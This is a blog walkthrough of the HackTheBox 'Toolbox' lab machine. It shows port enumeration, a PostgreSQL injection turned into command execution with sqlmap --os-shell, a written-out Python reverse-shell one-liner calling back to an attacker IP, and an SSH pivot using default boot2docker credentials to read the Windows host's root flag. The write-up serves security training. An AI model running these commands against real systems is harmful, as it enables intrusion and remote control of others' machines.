---
title: "Hackthebox Toolbox Walkthrough"
description: "Hackthebox Toolbox Walkthrough"
date: 2026-11-27 00:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Toolbox,Walkthrough,Windows]
image :
    path : /assets/img/toolbox/banner.png
---

- Toolbox is a Windows Easy Level Machine with a Docker twist . the admin login page is vulnerable to a PostgreSQL injection , which i turn into command execution with sqlmap and a reverse shell as postgres inside a docker container for the user flag . that docker container is actually running under a Docker Toolbox VirtualBox VM , so i SSH to the gateway with the well known boot2docker credentials and reach the Windows host filesystem through the mounted C drive to grab the root flag .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

The nmap scan shows FTP with anonymous login , SSH , SMB and an HTTPS site whose certificate references admin.megalogistic.com .

```
nmap -sC -sV -p- 10.129.96.171 --min-rate=5000
```

```
21/tcp    open  ftp           FileZilla ftpd 0.9.60 beta
|_-r-xr-xr-x 1 ftp ftp      242520560 Feb 18  2020 docker-toolbox.exe
22/tcp    open  ssh           OpenSSH for_Windows_7.7
443/tcp   open  ssl/http      Apache httpd 2.4.38 ((Debian))
| ssl-cert: Subject: commonName=admin.megalogistic.com
```

The anonymous FTP holds a single file , docker-toolbox.exe , which is already a strong hint about how this box is built .

```
ftp 10.129.96.171
ftp> mget docker-toolbox.exe
```

Adding admin.megalogistic.com to my hosts file brings up an administrator login portal .

```
whatweb https://admin.megalogistic.com/
```

```
Title[Administrator Login], PHP[7.3.14]
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

I capture the login POST request and throw it at sqlmap , which finds the username parameter is injectable against a PostgreSQL backend . since the current user is a DBA , sqlmap can give me a command shell with COPY FROM PROGRAM .

```
sqlmap -r req.txt --os-shell
```

```
[18:26:38] [INFO] going to use 'COPY ... FROM PROGRAM ...' command execution
os-shell> whoami
command standard output: 'postgres'
```

The os-shell is clunky for a reverse shell , so i use the python one liner through it to get a proper connection back .

```
os-shell> /usr/bin/python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.16.63",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn("sh")'
```

The shell is postgres inside a docker container . the user flag sits one directory up from the postgres data directory .

```
postgres@bc56e3cc55e9:/var/lib/postgresql$ cat user.txt
```

![](/assets/img/toolbox/20260523185235.png)

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

The docker-toolbox.exe hint from FTP matters here . Docker Toolbox runs its containers inside a VirtualBox boot2docker VM , and that VM uses the well known default credentials docker / tcuser . my container is on 172.17.0.2 , so the Docker host VM is the gateway at 172.17.0.1 . i SSH straight to it .

```
postgres@bc56e3cc55e9:/var/lib/postgresql/11/main$ ssh docker@172.17.0.1
docker@172.17.0.1's password: tcuser
```

Now i am on the tinycore boot2docker host , and the Windows machine's C drive is mounted at `/c` . the administrator desktop , and the root flag , are reachable right there .

```
docker@box:~$ cat /c/Users/Administrator/Desktop/root.txt
```

![](/assets/img/toolbox/20260523192923.png)

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
